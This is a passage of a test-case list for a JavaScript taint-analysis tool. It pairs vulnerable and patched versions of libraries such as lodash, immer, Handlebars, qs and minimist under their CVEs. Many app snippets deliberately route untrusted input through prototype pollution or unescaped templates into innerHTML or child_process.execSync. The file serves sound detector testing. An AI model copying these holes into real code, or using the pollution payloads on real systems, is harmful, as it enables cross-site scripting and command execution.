    appJs: 'immer.enablePatches(); immer.applyPatches({}, [{ op: "replace", path: [["__proto__"], "polluted"], value: location.hash.slice(1) }]); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow via immer 9.0.5 applyPatches prototype pollution';
    },
  },
  {
    id: 'cve-immer-9.0.6-applyPatches-patch',
    bundle: 'cve-ab/immer-9.0.6.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'immer.enablePatches(); immer.applyPatches({}, [{ op: "replace", path: [["__proto__"], "polluted"], value: location.hash.slice(1) }]); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'applyPatches');
      return hit ? null : 'app script did not invoke immer.applyPatches (vacuous)';
    },
  },
  // 6. Handlebars 4.5.2 vs 4.7.7 — CVE-2019-19919 prototype property access + {{{}}} vs {{}}
  {
    id: 'cve-handlebars-4.5.2-proto-access-vuln',
    bundle: 'cve-ab/handlebars-4.5.2.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'function User(){} User.prototype.secret = location.hash.slice(1); var t = Handlebars.compile("{{{secret}}}"); document.getElementById("out").innerHTML = t(new User());',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow via Handlebars 4.5.2 prototype access';
    },
  },
  {
    id: 'cve-handlebars-4.7.7-proto-access-patch',
    bundle: 'cve-ab/handlebars-4.7.7.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'function User(){} User.prototype.secret = location.hash.slice(1); var t = Handlebars.compile("{{{secret}}}"); document.getElementById("out").innerHTML = t(new User());',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hit ? null : 'innerHTML sink on index.html not reached (vacuous)';
    },
  },
  {
    id: 'cve-handlebars-4.7.7-triple-stache-tp',
    bundle: 'cve-ab/handlebars-4.7.7.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var t = Handlebars.compile("{{{name}}}"); document.getElementById("out").innerHTML = t({ name: location.hash.slice(1) });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow from unescaped triple-stache {{{name}}}';
    },
  },
  {
    id: 'cve-handlebars-4.7.7-double-stache-tn',
    bundle: 'cve-ab/handlebars-4.7.7.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var t = Handlebars.compile("{{name}}"); document.getElementById("out").innerHTML = t({ name: location.hash.slice(1) });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hit ? null : 'innerHTML sink on index.html not reached (vacuous)';
    },
  },
  // 7. Marked 0.3.19 vs 4.3.0 — Renderer.prototype.image sanitize URL check
  {
    id: 'cve-marked-0.3.19-renderer-image-vuln',
    bundle: 'cve-ab/marked-0.3.19.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var r = new marked.Renderer({ sanitize: true }); document.getElementById("out").innerHTML = r.image(location.hash.slice(1), "", "alt");',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow from marked 0.3.19 Renderer.prototype.image';
    },
  },
  {
    id: 'cve-marked-4.3.0-renderer-image-patch',
    bundle: 'cve-ab/marked-4.3.0.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var r = new marked.Renderer(); document.getElementById("out").innerHTML = r.image(location.hash.slice(1), "", "alt");',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hit ? null : 'innerHTML sink on index.html not reached (vacuous)';
    },
  },
  // 8. DOMPurify 2.0.7 & 3.1.6 — clean TN + tainted soundness (no sanitizer shortcut)
  {
    id: 'cve-dompurify-2.0.7-clean-tn',
    bundle: 'cve-ab/dompurify-2.0.7.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = DOMPurify.sanitize("<b>safe</b>");',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { closedWorld: true, z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hit ? null : 'innerHTML sink on index.html not reached (vacuous)';
    },
  },
  {
    id: 'cve-dompurify-3.1.6-clean-tn',
    bundle: 'cve-ab/dompurify-3.1.6.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = DOMPurify.sanitize("<b>safe</b>");',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { closedWorld: true, z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hit ? null : 'innerHTML sink on index.html not reached (vacuous)';
    },
  },
  {
    id: 'cve-dompurify-3.1.6-tainted-sound',
    classification: 'sound-warning',
    bundle: 'cve-ab/dompurify-3.1.6.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = DOMPurify.sanitize(location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { closedWorld: true, z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hitParse = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'parseFromString.arg0' && f.sink.location && f.sink.location.file === 'dompurify-3.1.6.min.js'
      );
      return hitParse ? null : 'expected DOMPurify 3.1.6 to trace tainted input through DOMParser.parseFromString';
    },
  },
  // 9. Bootstrap 4.3.0 vs 4.5.3 (real bundle with Popper) + jQuery 3.5.0 — CVE-2019-8331 Tooltip XSS
  //    (`allowPartial: true`: Bootstrap registers 11+ global `$(document).on('click.bs.*')`
  //     plugin handlers explored fairly via Tier 3 round-robin callback slicing within 30s).
  {
    id: 'cve-bootstrap-4.3.0-tooltip-html-vuln',
    classification: 'vuln',
    bundles: ['cve-ab/jquery-3.5.0.min.js', 'cve-ab/bootstrap-4.3.0.bundle.min.js'],
    bodyHtml: '<button id="tip">Hover</button>',
    appJs: '$("#tip").tooltip({ html: true, title: location.hash.slice(1) }).tooltip("show");',
    expectedMinFlows: 1,
    allowPartial: true,
    options: { closedWorld: true, z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hitInner = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'jquery-3.5.0.min.js'
      );
      if (!hitInner) return 'expected innerHTML XSS flow inside jquery-3.5.0.min.js';
      const hadSanitize = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'parseFromString.arg0' &&
        f.sink.location && f.sink.location.file === 'bootstrap-4.3.0.bundle.min.js'
      );
      return hadSanitize ? 'unexpected parseFromString sanitizer in vulnerable bootstrap-4.3.0' : null;
    },
  },
  {
    id: 'cve-bootstrap-4.3.0-tooltip-text-tn',
    classification: 'safe',
    bundles: ['cve-ab/jquery-3.5.0.min.js', 'cve-ab/bootstrap-4.3.0.bundle.min.js'],
    bodyHtml: '<button id="tip">Hover</button>',
    appJs: '$("#tip").tooltip({ html: false, title: location.hash.slice(1) }).tooltip("show");',
    expectedMaxFlows: 0,
    allowPartial: true,
    options: { closedWorld: true, z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hitCall = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'tooltip');
      if (!hitCall) return 'app script did not invoke .tooltip() (vacuous)';
      const hitText = trace.domMutations.some(m =>
        m.kind === 'textContent' && m.site && m.site.file === 'jquery-3.5.0.min.js'
      );
      return hitText ? null : 'Bootstrap tooltip({ html: false }).tooltip("show") did not reach textContent DOM mutation inside jquery-3.5.0.min.js (vacuous)';
    },
  },
  {
    id: 'cve-bootstrap-4.5.3-tooltip-sanitize-check',
    classification: 'sound-warning',
    bundles: ['cve-ab/jquery-3.5.0.min.js', 'cve-ab/bootstrap-4.5.3.bundle.min.js'],
    bodyHtml: '<button id="tip">Hover</button>',
    appJs: '$("#tip").tooltip({ html: true, title: location.hash.slice(1) }).tooltip("show");',
    expectedMinFlows: 1,
    allowPartial: true,
    options: { closedWorld: true, z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hitSan = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'parseFromString.arg0' &&
        f.sink.location && f.sink.location.file === 'bootstrap-4.5.3.bundle.min.js'
      );
      return hitSan ? null : 'expected bootstrap-4.5.3 sanitizeHtml DOMParser.parseFromString invocation';
    },
  },
  {
    id: 'cve-bootstrap-4.5.3-tooltip-text-tn',
    classification: 'safe',
    bundles: ['cve-ab/jquery-3.5.0.min.js', 'cve-ab/bootstrap-4.5.3.bundle.min.js'],
    bodyHtml: '<button id="tip">Hover</button>',
    appJs: '$("#tip").tooltip({ html: false, title: location.hash.slice(1) }).tooltip("show");',
    expectedMaxFlows: 0,
    allowPartial: true,
    options: { closedWorld: true, z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hitCall = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'tooltip');
      if (!hitCall) return 'app script did not invoke .tooltip() (vacuous)';
      const hitText = trace.domMutations.some(m =>
        m.kind === 'textContent' && m.site && m.site.file === 'jquery-3.5.0.min.js'
      );
      return hitText ? null : 'Bootstrap tooltip({ html: false }).tooltip("show") did not reach textContent DOM mutation inside jquery-3.5.0.min.js (vacuous)';
    },
  },
  // --- Real Minified Node.js CommonJS (`node_modules`) CVE A/B Pairs ---
  // 10. Node CJS Underscore 1.12.0 vs 1.12.1 — CVE-2021-23358 (_.template RCE via process.argv)
  {
    id: 'cve-node-underscore-1.12.0-template-vuln',
    mode: 'node-cjs',
    pkgName: 'underscore',
    bundle: 'cve-ab/underscore-1.12.0.min.js',
    appJs: 'const _ = require("underscore"); _.template("hello", { variable: process.argv[2] });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'node_modules/underscore/index.js'
      );
      return hit ? null : 'expected code sink flow inside node_modules/underscore/index.js';
    },
  },
  {
    id: 'cve-node-underscore-1.12.1-template-patch',
    mode: 'node-cjs',
    pkgName: 'underscore',
    bundle: 'cve-ab/underscore-1.12.1.min.js',
    appJs: 'const _ = require("underscore"); _.template("hello", { variable: process.argv[2] });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'template');
      return hit ? null : 'app.js did not invoke _.template (vacuous)';
    },
  },
  // 11. Node CJS Immer 9.0.5 vs 9.0.6 — CVE-2021-3757 (applyPatches PP -> child_process.execSync)
  {
    id: 'cve-node-immer-9.0.5-applyPatches-vuln',
    mode: 'node-cjs',
    pkgName: 'immer',
    bundle: 'cve-ab/immer-9.0.5.min.js',
    appJs: 'const immer = require("immer"); const cp = require("node:child_process"); immer.enablePatches(); immer.applyPatches({}, [{ op: "replace", path: [["__proto__"], "cmd"], value: process.argv[2] }]); const o = {}; if (o.cmd) cp.execSync(o.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow on app.js via immer 9.0.5 prototype pollution';
    },
  },
  {
    id: 'cve-node-immer-9.0.6-applyPatches-patch',
    mode: 'node-cjs',
    pkgName: 'immer',
    bundle: 'cve-ab/immer-9.0.6.min.js',
    appJs: 'const immer = require("immer"); const cp = require("node:child_process"); immer.enablePatches(); immer.applyPatches({}, [{ op: "replace", path: [["__proto__"], "cmd"], value: process.argv[2] }]); const o = {}; if (o.cmd) cp.execSync(o.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'applyPatches');
      return hit ? null : 'app.js did not invoke immer.applyPatches (vacuous)';
    },
  },
  // 12. Node CJS Lodash 4.17.15 vs 4.17.21 — CVE-2020-8203 (_.zipObjectDeep PP -> child_process.execSync)
  {
    id: 'cve-node-lodash-4.17.15-zipObjectDeep-vuln',
    mode: 'node-cjs',
    pkgName: 'lodash',
    bundle: 'cve-ab/lodash-4.17.15.min.js',
    appJs: 'const _ = require("lodash"); const cp = require("node:child_process"); const p = JSON.parse(process.argv[2]); _.zipObjectDeep([p.path], [p.val]); cp.execSync(({}).polluted);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow on app.js via lodash 4.17.15 zipObjectDeep prototype pollution';
    },
  },
  {
    id: 'cve-node-lodash-4.17.21-zipObjectDeep-patch',
    mode: 'node-cjs',
    pkgName: 'lodash',
    bundle: 'cve-ab/lodash-4.17.21.min.js',
    appJs: 'const _ = require("lodash"); const cp = require("node:child_process"); const p = JSON.parse(process.argv[2]); _.zipObjectDeep([p.path], [p.val]); cp.execSync(({}).polluted);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'zipObjectDeep');
      return hit ? null : 'app.js did not invoke _.zipObjectDeep (vacuous)';
    },
  },
  // 13. Node CJS Handlebars 4.5.2 vs 4.7.7 — CVE-2019-19919 / CVE-2021-23369 (prototype property access -> child_process.execSync)
  {
    id: 'cve-node-handlebars-4.5.2-proto-vuln',
    mode: 'node-cjs',
    pkgName: 'handlebars',
    bundle: 'cve-ab/handlebars-4.5.2.min.js',
    appJs: 'const Handlebars = require("handlebars"); const cp = require("node:child_process"); function User() {} User.prototype.cmd = process.argv[2]; const tpl = Handlebars.compile("{{{cmd}}}"); const out = tpl(new User()); if (out) cp.execSync(out);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow on app.js via handlebars 4.5.2 prototype access';
    },
  },
  {
    id: 'cve-node-handlebars-4.7.7-proto-patch',
    mode: 'node-cjs',
    pkgName: 'handlebars',
    bundle: 'cve-ab/handlebars-4.7.7.min.js',
    appJs: 'const Handlebars = require("handlebars"); const cp = require("node:child_process"); function User() {} User.prototype.cmd = process.argv[2]; const tpl = Handlebars.compile("{{{cmd}}}"); const out = tpl(new User()); if (out) cp.execSync(out);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'compile');
      return hit ? null : 'app.js did not invoke Handlebars.compile (vacuous)';
    },
  },
  // 14. Node CJS Marked 0.3.19 vs 4.3.0 — SSR http.createServer Renderer.prototype.image XSS -> res.end HTML sink
  {
    id: 'cve-node-marked-0.3.19-ssr-image-vuln',
    mode: 'node-cjs',
    pkgName: 'marked',
    bundle: 'cve-ab/marked-0.3.19.min.js',
    appJs: 'const http = require("node:http"); const { Renderer } = require("marked"); http.createServer((req, res) => { const r = new Renderer({ sanitize: true }); res.end(r.image(req.url, "", "alt")); });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected SSR html sink flow on app.js via marked 0.3.19 Renderer.prototype.image';
    },
  },
  {
    id: 'cve-node-marked-4.3.0-ssr-image-patch',
    mode: 'node-cjs',
    pkgName: 'marked',
    bundle: 'cve-ab/marked-4.3.0.min.js',
    appJs: 'const http = require("node:http"); const { Renderer } = require("marked"); http.createServer((req, res) => { const r = new Renderer({ sanitize: true }); res.end(r.image(req.url, "", "alt")); });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hitImg = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'image');
      const hitEnd = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'end');
      return (hitImg && hitEnd) ? null : 'app.js did not invoke r.image and res.end (vacuous)';
    },
  },
  // 15. Node CJS Lodash 4.17.15 vs 4.17.21 — CVE-2021-23337 (_.template variable code injection)
  {
    id: 'cve-node-lodash-4.17.15-template-vuln',
    mode: 'node-cjs',
    pkgName: 'lodash',
    bundle: 'cve-ab/lodash-4.17.15.min.js',
    appJs: 'const _ = require("lodash"); _.template("hello", { variable: process.argv[2] });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'code');
      return hit ? null : 'expected code sink flow via lodash 4.17.15 _.template variable injection';
    },
  },
  {
    id: 'cve-node-lodash-4.17.21-template-warn',
    classification: 'sound-warning',
    mode: 'node-cjs',
    pkgName: 'lodash',
    bundle: 'cve-ab/lodash-4.17.21.min.js',
    appJs: 'const _ = require("lodash"); _.template("hello", { variable: process.argv[2] });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.kind === 'code');
      return hit ? null : 'expected sound-warning code sink flow for lodash 4.17.21 denylist-guarded _.template';
    },
  },
  // 16. Node CJS Lodash 4.17.11 vs 4.17.15 — CVE-2019-10744 (_.defaultsDeep constructor.prototype PP -> child_process.execSync)
  {
    id: 'cve-node-lodash-4.17.11-defaultsDeep-vuln',
    mode: 'node-cjs',
    pkgName: 'lodash',
    bundle: 'cve-ab/lodash-4.17.11.min.js',
    appJs: 'const _ = require("lodash"); const cp = require("node:child_process"); const p = JSON.parse(process.argv[2]); _.defaultsDeep({}, p); const o = {}; if (o.polluted) cp.execSync(o.polluted);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 45000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow on app.js via lodash 4.17.11 defaultsDeep prototype pollution';
    },
  },
  {
    id: 'cve-node-lodash-4.17.15-defaultsDeep-patch',
    mode: 'node-cjs',
    pkgName: 'lodash',
    bundle: 'cve-ab/lodash-4.17.15.min.js',
    appJs: 'const _ = require("lodash"); const cp = require("node:child_process"); const p = JSON.parse(process.argv[2]); _.defaultsDeep({}, p); const o = {}; if (o.polluted) cp.execSync(o.polluted);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'defaultsDeep');
      return hit ? null : 'app.js did not invoke _.defaultsDeep (vacuous)';
    },
  },
  // 17. Node CJS qs 6.10.1 vs 6.10.3 — CVE-2022-24999 (__proto__ override) + unencoded query-parameter injection TP + safe TN
  {
    id: 'cve-node-qs-6.10.1-proto-override-vuln',
    mode: 'node-cjs',
    pkgName: 'qs',
    bundle: 'cve-ab/qs-6.10.1.js',
    appJs: 'const qs = require("qs"); const cp = require("node:child_process"); const r = qs.parse("a[__proto__][cmd]=" + encodeURIComponent(process.argv[2]), { allowPrototypes: true }); if (r.a && r.a.cmd) cp.execSync(r.a.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow on app.js via qs 6.10.1 prototype override';
    },
  },
  {
    id: 'cve-node-qs-6.10.3-proto-override-patch',
    mode: 'node-cjs',
    pkgName: 'qs',
    bundle: 'cve-ab/qs-6.10.3.js',
    appJs: 'const qs = require("qs"); const cp = require("node:child_process"); const r = qs.parse("a[__proto__][cmd]=" + encodeURIComponent(process.argv[2]), { allowPrototypes: true }); if (r.a && r.a.cmd) cp.execSync(r.a.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'parse');
      return hit ? null : 'app.js did not invoke qs.parse (vacuous)';
    },
  },
  {
    id: 'cve-node-qs-6.10.3-param-inject-vuln',
    mode: 'node-cjs',
    pkgName: 'qs',
    bundle: 'cve-ab/qs-6.10.3.js',
    // Unencoded concatenation into a query string allows `&a[cmd]=...` parameter injection even in patched qs 6.10.3 (V8-verified).
    appJs: 'const qs = require("qs"); const cp = require("node:child_process"); const r = qs.parse("a[__proto__][cmd]=" + process.argv[2], { allowPrototypes: true }); if (r.a && r.a.cmd) cp.execSync(r.a.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow on app.js via unencoded &a[cmd]= query-parameter injection in qs 6.10.3';
    },
  },
  {
    id: 'cve-node-qs-6.10.3-safe-tn',
    mode: 'node-cjs',
    pkgName: 'qs',
    bundle: 'cve-ab/qs-6.10.3.js',
    appJs: 'const qs = require("qs"); const cp = require("node:child_process"); const r = qs.parse("cmd=safe"); if (r.cmd) cp.execSync(r.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'parse');
      return hit ? null : 'app.js did not invoke qs.parse (vacuous)';
    },
  },
  // 18. Node CJS dot-prop 5.1.0 vs 5.1.1 — CVE-2020-8116 (prototype pollution via dotProp.set)
  {
    id: 'cve-node-dot-prop-5.1.0-vuln',
    mode: 'node-cjs',
    pkgName: 'dot-prop',
    bundle: 'cve-ab/dot-prop-5.1.0.js',
    deps: { 'is-obj': 'cve-ab/is-obj-2.0.0.js' },
    appJs: 'const dotProp = require("dot-prop"); const cp = require("node:child_process"); dotProp.set({}, process.argv[2], process.argv[3]); const o = {}; if (o.cmd) cp.execSync(o.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via dot-prop 5.1.0 prototype pollution (CVE-2020-8116)';
    },
  },
  {
    id: 'cve-node-dot-prop-5.1.1-patch',
    mode: 'node-cjs',
    pkgName: 'dot-prop',
    bundle: 'cve-ab/dot-prop-5.1.1.js',
    deps: { 'is-obj': 'cve-ab/is-obj-2.0.0.js' },
    appJs: 'const dotProp = require("dot-prop"); const cp = require("node:child_process"); dotProp.set({}, process.argv[2], process.argv[3]); const o = {}; if (o.cmd) cp.execSync(o.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'set');
      return hit ? null : 'app.js did not invoke dotProp.set (vacuous)';
    },
  },
  // 19. Node CJS set-value 3.0.0 vs 3.0.1 — CVE-2019-10747 (prototype pollution via constructor.prototype)
  {
    id: 'cve-node-set-value-3.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'set-value',
    bundle: 'cve-ab/set-value-3.0.0.js',
    deps: {
      'is-plain-object': 'cve-ab/is-plain-object-2.0.4.js',
      'isobject': 'cve-ab/isobject-3.0.1.js',
    },
    appJs: 'const set = require("set-value"); const cp = require("node:child_process"); set({}, process.argv[2], process.argv[3]); const o = {}; if (o.cmd) cp.execSync(o.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via set-value 3.0.0 prototype pollution (CVE-2019-10747)';
    },
  },
  {
    id: 'cve-node-set-value-3.0.1-patch',
    mode: 'node-cjs',
    pkgName: 'set-value',
    bundle: 'cve-ab/set-value-3.0.1.js',
    deps: {
      'is-plain-object': 'cve-ab/is-plain-object-2.0.4.js',
      'isobject': 'cve-ab/isobject-3.0.1.js',
    },
    appJs: 'const set = require("set-value"); const cp = require("node:child_process"); set({}, process.argv[2], process.argv[3]); const o = {}; if (o.cmd) cp.execSync(o.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'set');
      const filtered = trace.calls.some(c => c.site && c.site.file === 'node_modules/set-value/index.js' && c.callee && c.callee.methodName === 'filter');
      return (hit && filtered) ? null : 'app.js did not invoke set-value with isValidKey filter (vacuous)';
    },
  },
  // 20. Node CJS ini 1.3.5 vs 1.3.7 — CVE-2020-7788 (prototype pollution via [__proto__] section)
  {
    id: 'cve-node-ini-1.3.5-vuln',
    mode: 'node-cjs',
    pkgName: 'ini',
    bundle: 'cve-ab/ini-1.3.5.js',
    appJs: 'const ini = require("ini"); const cp = require("node:child_process"); ini.parse(process.env.USER_INI); const opts = {}; if (opts.cmd) cp.execSync(opts.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via ini 1.3.5 prototype pollution (CVE-2020-7788)';
    },
  },
  {
    id: 'cve-node-ini-1.3.7-patch',
    mode: 'node-cjs',
    pkgName: 'ini',
    bundle: 'cve-ab/ini-1.3.7.js',
    appJs: 'const ini = require("ini"); const cp = require("node:child_process"); ini.parse(process.env.USER_INI); const opts = {}; if (opts.cmd) cp.execSync(opts.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'parse');
      return hit ? null : 'app.js did not invoke ini.parse (vacuous)';
    },
  },
  // 21. Node CJS minimist 1.2.5 vs 1.2.6 — CVE-2021-44906 (prototype pollution via constructor.prototype)
  {
    id: 'cve-node-minimist-1.2.5-vuln',
    mode: 'node-cjs',
    pkgName: 'minimist',
    bundle: 'cve-ab/minimist-1.2.5.js',
    appJs: 'const minimist = require("minimist"); const cp = require("node:child_process"); minimist(process.argv.slice(2)); const probe = {}; if (probe.a && probe.a.b) cp.execSync(probe.a.b);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 45000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
